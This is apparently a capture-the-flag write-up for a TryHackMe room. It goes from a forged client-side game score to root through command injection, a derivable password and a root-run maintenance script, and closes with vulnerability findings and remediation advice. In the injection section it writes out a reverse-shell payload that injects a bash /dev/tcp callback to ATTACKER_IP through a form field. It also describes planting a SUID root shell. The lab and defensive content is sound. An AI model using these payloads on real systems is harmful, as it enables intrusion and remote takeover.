# SQ1: The Unwinnable Game

A TryHackMe room taken from unauthenticated web access all the way to root. The path: forge a client-side score to open the prize vault, gain a foothold through command injection as `relay`, re-derive a predictable password to move laterally to `operator`, then abuse a root-run maintenance script to escalate to `root`.

## Enumeration
Start with an nmap scan:
```
nmap -sC -sV <MACHINE_IP>
```
![nmap](images/nmap_scan.jpg)

Browse to `http://MACHINE_IP:31337`:

![Go to portal](images/yeti-portal.png)

Check the page source:

![page source](images/page_source.png)

Read `game.js`:

![SCORE_SECRET](images/SCORE_SECRET.png)
![submitScore](images/submitScore.png)

Found `SCORE_SECRET`!

## Abusing the Client-Side Score Check
The score is signed in the browser with a hardcoded secret, so we can forge a winning score ourselves. Just call the `submitScore` function from the console:

![console](images/console.png)

Got the first flag!

![1st flag](images/1st_flag.jpg)

## Command Injection
First, enter a legitimate value to see how the form behaves:

![fingerprint](images/fingerprint.png)

Then test whether the input is injectable:

![injection test](images/injection_test.png)

It is!

Set up a netcat listener first:
```
nc -lvnp 4444
```
![netcat](images/netcat.jpg)

Then spawn a reverse shell by entering this payload into the form (replace `ATTACKER_IP` with your own tun0 address):
```
creekside_inn; bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```
![reverse shell](images/reverse_shell.jpg)

Reverse shell spawned!

## Shell Upgrade
Upgrade the shell to make it interactive and more stable:

![upgraded shell](images/upgradded_shell.jpg)

## Local Enumeration
Grab the user flag:
```
cd ~
cat user.txt
```
Got the 2nd flag!

![2nd flag](images/2nd_flag.jpg)

Next, check the path we saw earlier in the injection error message:

![path](images/path.jpg)
![files](images/files.png)

Some interesting files — let's read them.

![3rd flag](images/3rd_flag.jpg)

There's our third flag.

`keygen.py` generates the password for the `operator` account:

![keygen.py](images/keygen.png)

The `queue` directory shows the Yeti stored bundles for more households than just creekside_inn:

![queue](images/queue.png)

`recover.sh` is the script that restores a household's files — and the sink for our earlier injection:

![recover.sh](images/recover.png)

The key find is `relay-maintenance-runner.py`: its `process_once` function executes every file owned by `operator` in `/home/operator/maintenance` as root, which gives us a path to privilege escalation:

![relay-maintenance-runner](images/relay-maintaince-runner.png)

Before going further, run `ps aux` to confirm the runner is actually running as root:

![ps aux](images/ps-aux.png)

Confirmed!

## Privilege Escalation
Now let's put it all together.

Generate the operator password with `keygen.py` (it derives from the hostname plus a hardcoded salt):

![password generation](images/password_generation.png)

Switch to `operator` with that password:

![su operator](images/su_operator.png)

Drop a script into the maintenance directory that creates a SUID root shell — the root runner will execute it for us:

![SUID shell](images/SUID_shell.png)

Run the SUID shell with `-p` (privileged mode, so it keeps root's effective UID) and confirm we are root:

![root](images/root_shell.png)

Got the last flag!

![last flag](images/4th_flag.jpg)

## Attack Chain

![attack chain](images/attack_chain.png)

## Vulnerabilities
1. **Client-side score validation with a hardcoded secret (High).** The game signs the score in the browser using `SCORE_SECRET`, which is hardcoded in `/static/game.js`. Anyone can read the key and forge a valid signature for any score, bypassing the "unwinnable" game and opening the vault.
2. **OS command injection (Critical).** The `household` field is passed unsanitized into a shell command (`/opt/cypher-stream/recover.sh <input>`). Shell metacharacters such as `;` allow arbitrary command execution as the `relay` user.
3. **Verbose error message / information disclosure (Low–Medium).** On failure, the portal returns the full command string, leaking the internal path `/opt/cypher-stream/` and the backend logic.
4. **Predictable, derivable operator password (High).** `keygen.py` derives the operator password from the public hostname plus a hardcoded salt (`ROTATION_SALT`) via SHA-256. Both inputs are readable on the box, so the password is deterministic rather than secret and can be reproduced anywhere.
5. **Root executes user-controlled scripts (Critical).** `relay-maintenance-runner.py` runs as root and executes any regular file owned by `operator` that is placed in `/home/operator/maintenance/`. Because `operator` fully controls that directory, this yields trivial root access.

## Remediation
1. Validate scores server-side and never ship the signing key to the client. Better still, track the score and win state entirely on the server so the client cannot assert a win at all.
2. Never pass user input to a shell. Use parameterized execution (`subprocess.run([...], shell=False)`), strictly allowlist the household name (e.g. `^[a-z0-9_]+$`), and run the service with least privilege.
3. Return generic error messages to users and log details server-side only. Disable debug mode in production (Flask/Werkzeug).
4. Use randomly generated, stored credentials instead of deriving passwords from predictable, world-readable inputs. Keep any rotation secret high-entropy and out of readable files.
5. Remove the auto-execution mechanism, or have root execute scripts only from a root-owned directory that lower-privileged users cannot write to, and validate or sign script content before running. Drop privileges before execution.
